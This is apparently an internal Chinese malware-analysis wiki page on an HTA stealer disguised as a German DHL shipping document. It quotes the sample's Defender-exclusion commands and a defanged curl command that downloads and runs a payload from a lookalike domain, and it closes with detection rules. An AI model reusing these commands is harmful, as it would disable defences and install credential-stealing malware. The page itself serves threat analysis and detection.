---
type: sample-analysis
title: "Windows 2026-11 TelegramStealer（首次入库家族）德国 DHL 快递无边框转圈 UI 诱骗 DHL_Sendungsdokument.hta（Defender 排除 + curl ngrok 头实样）"
track: "密码框诱导"
platform: "Windows"
family: "TelegramStealer-DHLUI-HTA"
sha256: "b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8"
sample_date: "2026-11-28"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b9f0cb6ad1d382c2/b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.hta"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.zip"
parent_page: "[事件] CoGUI中文背景钓鱼套件仿冒DHL等66品牌万余域名套取卡密.md"
attack_surface: ["Windows-HTA-Deceptive-UI", "Windows-Defender-Tampering", "Messaging-Account-Stealer"]
coercion_mechanisms: ["german-dhl-shipping-document-frameless-loading-spinner-lure"]
evasion_techniques: ["frameless-390x100-centered-loading-ui-decoy", "add-mppreference-temp-and-exe-exclusion", "ngrok-skip-browser-warning-curl-header"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-11 TelegramStealer（首次入库家族）德国 DHL 快递无边框转圈 UI 诱骗 DHL_Sendungsdokument.hta（Defender 排除 + curl ngrok 头实样）

> 归属主线：`密码框诱导` | 平台：`Windows` | 家族：`TelegramStealer-DHLUI-HTA` | 关联事件页：[[[事件] CoGUI中文背景钓鱼套件仿冒DHL等66品牌万余域名套取卡密]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8` |
| **归档 SHA-256（MalwareBazaar）** | `b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8` |
| **原始样本名 / 格式 / 体积** | `DHL_Sendungsdokument.hta` / `hta` / `2,614` bytes |
| **捕获时间 / 家族标签** | `2026-11-28` / `TelegramStealer` |
| **本地解压样本路径（永久留存）** | [b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.hta](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b9f0cb6ad1d382c2/b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.hta) |
| **本地原始加密归档（永久留存）** | [b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b9f0cb6ad1d382c22d5853f03d8378399cd307bb5acc6556940c23da1762dfa8.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-11-28 实时捕获的 **全库首例 `TelegramStealer` 德语 DHL 快递视觉伪装 HTA 实样 `DHL_Sendungsdokument.hta`**（2,614 字节，残留模板占位符 `px.src='{{PIXEL}}'`）。样本极其注重前端交互欺骗：利用 `<hta:application border="none" caption="no" showintaskbar="no">` 在屏幕正中渲染出一个 390×100 深色无边框加载弹窗与 CSS 旋转动画，安抚受害者 **`Dokument wird geoeffnet — Bitte einen Moment...`**（“文档正在打开，请稍候…”）；与此同时后台向 `%TEMP%\d.ps1` 写入并静默执行 PowerShell，依次调用 **`Add-MpPreference -ExclusionPath $env:TEMP`** 与 **`Add-MpPreference -ExclusionProcess 'Dokument.exe'`** 致盲 Windows Defender，再以 `curl.exe -H "ngrok-skip-browser-warning: 1"` 从仿冒域 **`hxxps://dhl-paketstatus[.]de/e/09788242efe64dee`** 拉取 `Dokument.exe`（校验 `>100 KB` 后切换文字为 `Starte...` 并运行）窃取 Telegram 会话与凭据！

### 实测字节级取证证据
- 视觉转圈 UI + Defender 排除 + ngrok 隧道头全量铁证：`Dokument wird geoeffnet`、`Add-MpPreference -ExclusionPath $env:TEMP`、`Add-MpPreference -ExclusionProcess 'Dokument[.]exe'`、`curl[.]exe -s -S -L -H 'ngrok-skip-browser-warning: 1' -o $f 'hxxps://dhl-paketstatus[.]de/e/09788242efe64dee'`。

## 3. 端到端诱骗与执行链条

以德国 DHL 快递单据诱骗打开 `.hta` -> 弹出精致无边框转圈提示稳住受害者 -> 静默将 `%TEMP%` 与 `Dokument.exe` 加入 Defender 白名单 -> 借 `ngrok` 跳过头经 `curl.exe` 下载运行 `TelegramStealer` 盗取会话。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.hta` 含 `Add-MpPreference` + `ngrok-skip-browser-warning` + `curl.exe` 下载 `%TEMP%\*.exe` 直接 100% 静态判黑；`HSDR` 对 `mshta.exe` 派生 PowerShell 修改 Defender 排除项秒级熔断。
